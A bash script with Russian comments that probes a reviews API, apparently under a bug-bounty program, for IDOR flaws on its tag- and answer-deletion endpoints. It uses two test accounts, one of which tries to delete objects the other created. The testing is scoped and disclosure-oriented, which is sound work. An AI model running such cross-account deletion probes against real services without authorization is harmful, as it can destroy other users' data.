#!/usr/bin/env bash
# delete_probe.sh — Шаг 3.1 (переделан): формат delete-tag/delete-answer + IDOR на DELETE.
#
# Исправления против первой версии:
#  1) «жив ли тег» нельзя смотреть через firm/tags (там тегов нет) -> используем
#     СООБЩЕНИЕ ответа + повторный вызов (идемпотентность) + review/index для ответов.
#  2) query-вариант отправлялся без -X POST -> уходил GET -> 405. Теперь явный POST.
#
# Фазы:
#   A. delete-tag: формат (query+POST) на СВОЁМ теге 47862903, затем повтор -> должен «не найден»
#   B. delete-answer: то же на СВОЁМ ответе 3364611, подтверждение через review/index
#   C. ACC1 создаёт СВОИ тег и ответ на своём отзыве 13386107
#   D. IDOR: ACC2 пытается удалить ЧУЖИЕ тег/ответ -> ожидаем 403
#   E. Подтверждение у ACC1: объекты на месте
#
# Usage: bash _tools/delete_probe.sh   (читать ./.ai-out/delete_probe.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
T1="$MR_ACC1_JWT"
T2="$MR_ACC2_JWT"
R1=13386107   # отзыв ACC1 (фирма 96978)
R2=13386108   # отзыв ACC2 (фирма 97071)
F1=96978
F2=97071
TAG2=47862903 # наш тег на R2
ANS2=3364611  # наш ответ на R2
PAUSE=1.0

echo "=== DELETE PROBE $(date -Is) ==="

post_q() { # post_q <token> <path-with-query> <label>
  local tok="$1" path="$2" label="$3"
  printf -- '--- %-46s ' "$label"
  curl -s -m 30 -g -X POST -H "Authorization: Bearer $tok" -H "$H_BB" -H 'Content-Length: 0' \
    "$API$path" -o /tmp/pq.json -w 'http=%{http_code}\n'
  printf '    %s\n' "$(head -c 300 /tmp/pq.json)"
  sleep $PAUSE
}

post_json() { # post_json <token> <path> <json> <label>
  local tok="$1" path="$2" body="$3" label="$4"
  printf -- '--- %-46s ' "$label"
  curl -s -m 30 -g -X POST -H "Authorization: Bearer $tok" -H "$H_BB" \
    -H 'Content-Type: application/json' -d "$body" "$API$path" -o /tmp/pj.json -w 'http=%{http_code}\n'
  printf '    %s\n' "$(head -c 300 /tmp/pj.json)"
  sleep $PAUSE
}

# ---------------- A. delete-tag: формат ----------------
echo
echo "############ A. delete-tag — формат тела (СВОЙ тег $TAG2) ############"
post_q  "$T2" "/review/delete-tag?tag_id=$TAG2" "A1 POST ?tag_id=N (пустое тело)"
post_q  "$T2" "/review/delete-tag?tag_id=$TAG2" "A2 повтор того же (эффект был?)"

# ---------------- B. delete-answer: формат ----------------
echo
echo "############ B. delete-answer — формат тела (СВОЙ ответ $ANS2) ############"
echo "reviewAnswer до: $(curl -s -m 30 -g -H "Authorization: Bearer $T2" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F2" | grep -o '"reviewAnswer":{[^}]*}' | head -c 200)"
sleep $PAUSE
post_q  "$T2" "/review/delete-answer?answer_id=$ANS2" "B1 POST ?answer_id=N (пустое тело)"
post_q  "$T2" "/review/delete-answer?answer_id=$ANS2" "B2 повтор того же (эффект был?)"
echo "reviewAnswer после: $(curl -s -m 30 -g -H "Authorization: Bearer $T2" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F2" | grep -o '"reviewAnswer":[^,]*' | head -c 120)"
sleep $PAUSE

# ---------------- C. ACC1 создаёт свои объекты для IDOR-теста ----------------
echo
echo "############ C. ACC1 создаёт СВОИ тег и ответ на R1=$R1 ############"
printf -- '--- %-46s ' "C1 ACC1 create-tag на R1"
curl -s -m 30 -g -X POST -H "Authorization: Bearer $T1" -H "$H_BB" -H 'Content-Type: application/json' \
  -d '{"ReviewTag":{"content":"idortarget"}}' "$API/review/create-tag?review_id=$R1" -o /tmp/c1.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/c1.json)"
TAG1=$(python3 -c "import json;d=json.load(open('/tmp/c1.json'));print((d.get('data') or {}).get('id') or d.get('id') or '')" 2>/dev/null)
echo "    TAG1=${TAG1:-нет}"
sleep $PAUSE

printf -- '--- %-46s ' "C2 ACC1 create-answer на R1"
curl -s -m 30 -g -X POST -H "Authorization: Bearer $T1" -H "$H_BB" -H 'Content-Type: application/json' \
  -d '{"ReviewAnswer":{"message":"IDOR-цель: ответ владельца ACC1"}}' \
  "$API/review/create-answer?review_id=$R1&complain=0" -o /tmp/c2.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/c2.json)"
ANS1=$(python3 -c "import json;d=json.load(open('/tmp/c2.json'));print((d.get('data') or {}).get('id') or '')" 2>/dev/null)
echo "    ANS1=${ANS1:-нет}"
sleep $PAUSE

# ---------------- D. IDOR: ACC2 удаляет ЧУЖИЕ объекты ----------------
echo
echo "############ D. IDOR-DELETE: ACC2 -> объекты ACC1 ############"
if [ -n "${TAG1:-}" ]; then
  post_q "$T2" "/review/delete-tag?tag_id=$TAG1" "D1 ACC2 delete-tag ЧУЖОГО тега $TAG1"
else
  echo "D1 пропущен: TAG1 не получен"
fi
if [ -n "${ANS1:-}" ]; then
  post_q "$T2" "/review/delete-answer?answer_id=$ANS1" "D2 ACC2 delete-answer ЧУЖОГО ответа $ANS1"
else
  echo "D2 пропущен: ANS1 не получен"
fi

# ---------------- E. Подтверждение у владельца ----------------
echo
echo "############ E. Проверка целостности у ACC1 ############"
curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1" -o /tmp/e1.json -w 'E review/index ACC1 http=%{http_code}\n'
python3 - <<'PY'
import json
d=json.load(open('/tmp/e1.json'))
for r in d:
    a=r.get('reviewAnswer'); t=r.get('tags')
    print('review',r['id'],'| answer:', (a or {}).get('id') if isinstance(a,dict) else a,
          '| tags:', t if not isinstance(t,list) else [x.get('id') for x in t])
PY

echo
echo "=== END ==="
echo "Трактовка:"
echo "  A1/B1 = 200 + A2/B2 = «не найден» -> формат query+POST верный, объект удалён"
echo "  D1/D2 = 403 -> DELETE-IDOR защищён; E подтверждает, что чужие объекты целы"
echo "  D1/D2 = 200 -> КРИТИЧНО: удаление чужих тегов/ответов, PoC в отчёт"
